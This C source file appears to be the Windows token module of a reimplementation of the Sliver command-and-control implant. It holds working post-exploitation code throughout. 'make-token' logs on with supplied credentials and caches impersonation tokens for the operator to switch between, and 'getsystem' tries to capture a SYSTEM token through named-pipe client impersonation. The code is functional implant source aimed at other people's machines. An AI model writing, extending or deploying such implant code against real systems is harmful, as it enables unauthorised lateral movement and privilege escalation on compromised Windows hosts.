/* src/platform/win32/token.c - make-token and getsystem. */
#if !defined(_WIN32)
#error "src/platform/win32/token.c must only be compiled for win32 targets"
#endif

#include "sliver/token.h"

#include "sliver/log.h"
#include "sliver/platform.h"

#include <windows.h>

#include <ctype.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* LogonUser + ImpersonateLoggedOnUser, same shape as the Go implant. */
static unsigned long g_token_error = 0;

/* v0.22 token cache: `make-token` used to impersonate and then close the handle, so a later
 * `impersonate <user>` had nothing to re-activate. The reference implant keeps the token and
 * impersonate just switches to it, which is what operators expect after
 * `make-token` -> `rev2self` -> `impersonate`. Handles live for the process lifetime and are
 * closed only when the same key is replaced (a session rarely makes more than a handful). */
#define SLIVER_TOKEN_CACHE 8
typedef struct {
  char key[256]; /* lower-case "domain\\user" */
  HANDLE token;
} sliver_token_entry_t;

static sliver_token_entry_t g_tokens[SLIVER_TOKEN_CACHE];
static sliver_mutex_t *g_token_mutex = NULL;

static sliver_mutex_t *token_mutex(void) {
  if (g_token_mutex == NULL) {
    /* Benign race: two callers may both create a mutex; one wins, the other is leaked once.
     * Handlers run on the session thread today - this is belt and braces. */
    sliver_mutex_t *m = sliver_mutex_create();
    if (m != NULL) {
      g_token_mutex = m;
    }
  }
  return g_token_mutex;
}

static void token_key_from(const char *domain, const char *user, char *out, size_t cap) {
  size_t i = 0;
  out[0] = 0;
  if (user == NULL || user[0] == 0 || cap < 2) {
    return;
  }
  if (domain != NULL && domain[0] != 0) {
    for (; domain[i] != 0 && i + 1 < cap; ++i) {
      out[i] = (char)tolower((unsigned char)domain[i]);
    }
    if (i + 1 < cap) {
      out[i++] = '\\';
    }
  }
  for (size_t j = 0; user[j] != 0 && i + 1 < cap; ++j) {
    out[i++] = (char)tolower((unsigned char)user[j]);
  }
  out[i] = 0;
}

/* Case-insensitive match on the user part: "alice", "CORP\\alice" and "corp\\alice" all find
 * the entry stored as "corp\\alice". */
static int token_key_matches(const char *key, const char *want) {
  const char *k = strrchr(key, '\\');
  const char *w = strrchr(want, '\\');
  k = (k != NULL) ? k + 1 : key;
  w = (w != NULL) ? w + 1 : want;
  return _stricmp(k, w) == 0;
}

static void token_cache_store(const char *domain, const char *user, HANDLE token) {
  sliver_mutex_t *m = token_mutex();
  char key[256];
  int slot = -1;
  int free_slot = -1;

  token_key_from(domain, user, key, sizeof(key));
  if (key[0] == 0 || m == NULL) {
    (void)CloseHandle(token);
    return;
  }
  sliver_mutex_lock(m);
  for (int i = 0; i < SLIVER_TOKEN_CACHE; ++i) {
    if (g_tokens[i].token == NULL && free_slot < 0) {
      free_slot = i;
    }
    if (g_tokens[i].token != NULL && strcmp(g_tokens[i].key, key) == 0) {
      slot = i;
      break;
    }
  }
  if (slot < 0) {
    slot = free_slot;
    if (slot < 0) {
      slot = 0; /* full: evict the oldest slot */
      (void)CloseHandle(g_tokens[slot].token);
    }
    (void)snprintf(g_tokens[slot].key, sizeof(g_tokens[slot].key), "%s", key);
  } else {
    (void)CloseHandle(g_tokens[slot].token);
  }
  g_tokens[slot].token = token;
  sliver_mutex_unlock(m);
}

int sliver_impersonate_cached(const char *username) {
  sliver_mutex_t *m = token_mutex();
  HANDLE token = NULL;
  int found = 0;

  if (username == NULL || username[0] == 0 || m == NULL) {
    return -1;
  }
  sliver_mutex_lock(m);
  for (int i = 0; i < SLIVER_TOKEN_CACHE; ++i) {
    if (g_tokens[i].token != NULL && token_key_matches(g_tokens[i].key, username)) {
      token = g_tokens[i].token;
      found = 1;
      break;
    }
  }
  sliver_mutex_unlock(m);
  if (!found) {
    LOG_DEBUG("token: impersonate %s: no cached token (make-token first)", username);
    return -1;
  }
  if (!ImpersonateLoggedOnUser(token)) {
    g_token_error = (unsigned long)GetLastError();
    LOG_DEBUG("token: ImpersonateLoggedOnUser(%s) failed (%lu)", username, g_token_error);
    return -1;
  }
  return 0;
}

unsigned long sliver_token_last_error(void) { return g_token_error; }
void sliver_token_set_error(unsigned long code) { g_token_error = code; }

/* DOMAIN\user of the token this thread is currently running as (falls back to
 * the process token). The Go implant reports the same shape; getenv("USERNAME")
 * used to return a bare user name that did not change after make-token. */
int sliver_token_owner(char *out, size_t cap) {
  HANDLE token = NULL;
  DWORD needed = 0;
  char *buf = NULL;
  TOKEN_USER *user;
  char name[256];
  char domain[256];
  DWORD name_len = (DWORD)sizeof(name);
  DWORD domain_len = (DWORD)sizeof(domain);
  SID_NAME_USE type;

  if (out == NULL || cap == 0) {
    return -1;
  }
  out[0] = '\0';
  if (!OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, TRUE, &token)) {
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
      return -1;
    }
  }
  (void)GetTokenInformation(token, TokenUser, NULL, 0, &needed);
  if (needed == 0) {
    (void)CloseHandle(token);
    return -1;
  }
  buf = (char *)malloc(needed);
  if (buf == NULL) {
    (void)CloseHandle(token);
    return -1;
  }
  if (!GetTokenInformation(token, TokenUser, buf, needed, &needed)) {
    free(buf);
    (void)CloseHandle(token);
    return -1;
  }
  user = (TOKEN_USER *)buf;
  if (!LookupAccountSidA(NULL, user->User.Sid, name, &name_len, domain, &domain_len, &type)) {
    free(buf);
    (void)CloseHandle(token);
    return -1;
  }
  if (domain[0] != '\0') {
    (void)snprintf(out, cap, "%s\\%s", domain, name);
  } else {
    (void)snprintf(out, cap, "%s", name);
  }
  free(buf);
  (void)CloseHandle(token);
  return 0;
}

int sliver_make_token(const char *username, const char *password, const char *domain,
                      uint32_t logon_type) {
  HANDLE token = NULL;
  BOOL ok;
  DWORD type = (DWORD)logon_type;
  /* LogonUser accepts these; the sliver client sends
   * LOGON_NEW_CREDENTIALS (9) for the "net use"-style case, which used to be
   * rewritten to INTERACTIVE and silently changed the operator's intent. */
  if (type != LOGON32_LOGON_INTERACTIVE && type != LOGON32_LOGON_NETWORK &&
      type != LOGON32_LOGON_BATCH && type != LOGON32_LOGON_SERVICE &&
      type != LOGON32_LOGON_UNLOCK && type != LOGON32_LOGON_NETWORK_CLEARTEXT &&
      type != LOGON32_LOGON_NEW_CREDENTIALS) {
    LOG_DEBUG("token: logon type %lu not supported by LogonUser, using INTERACTIVE",
              (unsigned long)type);
    type = LOGON32_LOGON_INTERACTIVE;
  }

  if (username == NULL || username[0] == 0) {
    return -1;
  }
  /* NEW_CREDENTIALS is only honoured by the WINNT50 provider: with PROVIDER_DEFAULT LogonUser
   * answers 1367 (the logon type is not permitted for this user), which is what the operator saw
   * for `make-token -u Dokey -p ...` even with the right password. The Go implant switches the
   * provider the same way; it also passes an empty domain string rather than NULL. */
  ok = LogonUserA(username, domain != NULL ? domain : "",
                  password != NULL ? password : "", type,
                  type == LOGON32_LOGON_NEW_CREDENTIALS ? LOGON32_PROVIDER_WINNT50
                                                        : LOGON32_PROVIDER_DEFAULT,
                  &token);
  if (!ok) {
    g_token_error = (unsigned long)GetLastError();
    LOG_DEBUG("token: LogonUser(%s\\%s) failed (%lu)", domain, username, g_token_error);
    return -1;
  }
  ok = ImpersonateLoggedOnUser(token);
  if (!ok) {
    LOG_DEBUG("token: ImpersonateLoggedOnUser failed (%lu)", (unsigned long)GetLastError());
    (void)CloseHandle(token);
    return -1;
  }
  /* Keep the handle so a later `impersonate <user>` can re-activate it (v0.22). */
  token_cache_store(domain, username, token);
  return 0;
}

/* Named-pipe impersonation with a bounded wait: an unbounded ConnectNamedPipe
 * froze the session (client saw "implant timeout"). */
int sliver_get_system(void) {
  char name[128];
  HANDLE pipe;
  OVERLAPPED ov;
  BOOL ok;

  (void)snprintf(name, sizeof(name), "\\\\.\\pipe\\sliver_%lu_%lu",
                 (unsigned long)GetCurrentProcessId(), (unsigned long)GetTickCount());
  pipe = CreateNamedPipeA(name, PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED,
                          PIPE_TYPE_MESSAGE | PIPE_WAIT | PIPE_REJECT_REMOTE_CLIENTS, 1, 4096,
                          4096, 0, NULL);
  if (pipe == INVALID_HANDLE_VALUE) {
    LOG_DEBUG("token: CreateNamedPipe failed (%lu)", (unsigned long)GetLastError());
    return -1;
  }
  memset(&ov, 0, sizeof(ov));
  ov.hEvent = CreateEventA(NULL, TRUE, FALSE, NULL);
  ok = ConnectNamedPipe(pipe, &ov) ? TRUE : (GetLastError() == ERROR_PIPE_CONNECTED);
  if (!ok && GetLastError() == ERROR_IO_PENDING) {
    /* No SYSTEM client shows up in a normal session: wait 3 s, then give up. */
    if (WaitForSingleObject(ov.hEvent, 3000) == WAIT_OBJECT_0) {
      DWORD dummy = 0;
      ok = GetOverlappedResult(pipe, &ov, &dummy, FALSE);
    }
  }
  if (ov.hEvent != NULL) {
    (void)CloseHandle(ov.hEvent);
  }
  if (ok && ImpersonateNamedPipeClient(pipe)) {
    HANDLE token = NULL;
    BOOL got = OpenThreadToken(GetCurrentThread(), TOKEN_DUPLICATE | TOKEN_QUERY, TRUE, &token);
    (void)RevertToSelf();
    if (token != NULL) {
      (void)CloseHandle(token);
    }
    (void)DisconnectNamedPipe(pipe);
    (void)CloseHandle(pipe);
    return got ? 0 : -1;
  }
  LOG_DEBUG("token: getsystem failed (%lu)", (unsigned long)GetLastError());
  (void)DisconnectNamedPipe(pipe);
  (void)CloseHandle(pipe);
  return -1;
}


